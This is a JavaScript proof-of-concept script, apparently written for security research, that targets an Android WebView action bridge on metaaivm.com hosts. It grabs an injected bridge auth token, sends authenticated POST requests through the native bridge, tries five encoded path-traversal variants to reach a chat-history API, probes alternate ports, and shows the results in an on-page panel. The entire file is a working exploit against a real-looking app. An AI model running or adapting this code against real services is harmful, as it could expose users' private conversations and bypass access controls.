(() => {
const marker="OWNED_NATURAL_ANDROID_BRIDGE_BOUNDARY_20261202";
const proof=document.createElement("section");proof.id="owned-natural-bridge-boundary-proof";proof.setAttribute("role","status");proof.style.cssText="position:relative;z-index:2147483647;margin:16px;padding:18px;border:4px solid #f59e0b;border-radius:12px;background:#211300;color:#fff8e8;font:700 13px/1.42 monospace;white-space:pre-wrap;overflow-wrap:anywhere";
const state={bridge:0,token:0,host:"",control:"pending",paths:[],ports:[],done:0};
function render(){const lines=[marker,"remoteExecution=1","actionBridge="+state.bridge,"bridgeTokenPresent="+state.token,"hostClass="+(state.host?"metaaivm":"missing"),"control="+state.control];for(const x of state.paths)lines.push("path."+x[0]+"="+x[1]);for(const x of state.ports)lines.push("port."+x[0]+"="+x[1]);lines.push("complete="+state.done);proof.textContent=lines.join("\n");if(!proof.isConnected&&document.body)document.body.prepend(proof);}render();if(!document.body)addEventListener("DOMContentLoaded",render,{once:true});
function direct(url,timeoutMs){return new Promise(resolve=>{const id="boundary-"+Date.now()+"-"+Math.random();let ended=false;const finish=v=>{if(ended)return;ended=true;try{delete window.__fwaSpacesActionResolvers[id];}catch(_){}resolve(v);};window.__fwaSpacesActionResolvers=window.__fwaSpacesActionResolvers||{};window.__fwaSpacesActionResolvers[id]={resolve:r=>finish(String(r.status)),reject:()=>finish("rejected")};try{window._fwaSpacesActionResponse.sendRequest(window.__fbAndroidBridgeAuthToken,id,url,"POST",JSON.stringify({"content-type":"application/json"}),"{}",false);}catch(e){finish("threw:"+String(e&&e.name||"Error"));}setTimeout(()=>finish("timeout"),timeoutMs);});}
let started=false;async function run(){state.bridge=typeof window._fwaSpacesActionResponse==="object"&&typeof window._fwaSpacesActionResponse.sendRequest==="function"?1:0;state.token=typeof window.__fbAndroidBridgeAuthToken==="string"&&window.__fbAndroidBridgeAuthToken.length?1:0;state.host=location.hostname.endsWith(".metaaivm.com")||location.hostname==="metaaivm.com"?location.hostname:"";render();if(started||!state.bridge||!state.token||!state.host)return;started=true;const origin=location.protocol+"//"+location.host;
state.control=await direct(origin+"/spaces/v2/public-url-response-inspector/session",12000);render();
const paths=[
["encoded_dots","/spaces/v2/%2e%2e/%2e%2e/api/chat/history"],
["mixed_dots","/spaces/v2/.%2e/.%2e/api/chat/history"],
["encoded_slashes","/spaces/v2/..%2f..%2fapi%2fchat%2fhistory"],
["encoded_backslashes","/spaces/v2/..%5c..%5capi%5cchat%5chistory"],
["double_encoded","/spaces/v2/%252e%252e/%252e%252e/api/chat/history"]
];
for(const x of paths){const v=await direct(origin+x[1],12000);state.paths.push([x[0],v]);render();}
const portCases=[
["http80","http://"+state.host+":80/spaces/v2/public-url-response-inspector/session"],
["https8443","https://"+state.host+":8443/spaces/v2/public-url-response-inspector/session"],
["http8080","http://"+state.host+":8080/spaces/v2/public-url-response-inspector/session"]
];
await Promise.all(portCases.map(async x=>{const v=await direct(x[1],10000);state.ports.push([x[0],v]);render();}));state.done=1;render();}
addEventListener("__fbAndroidBridgeAuthTokenInjected",run);run();const timer=setInterval(run,400);setTimeout(()=>clearInterval(timer),180000);
})();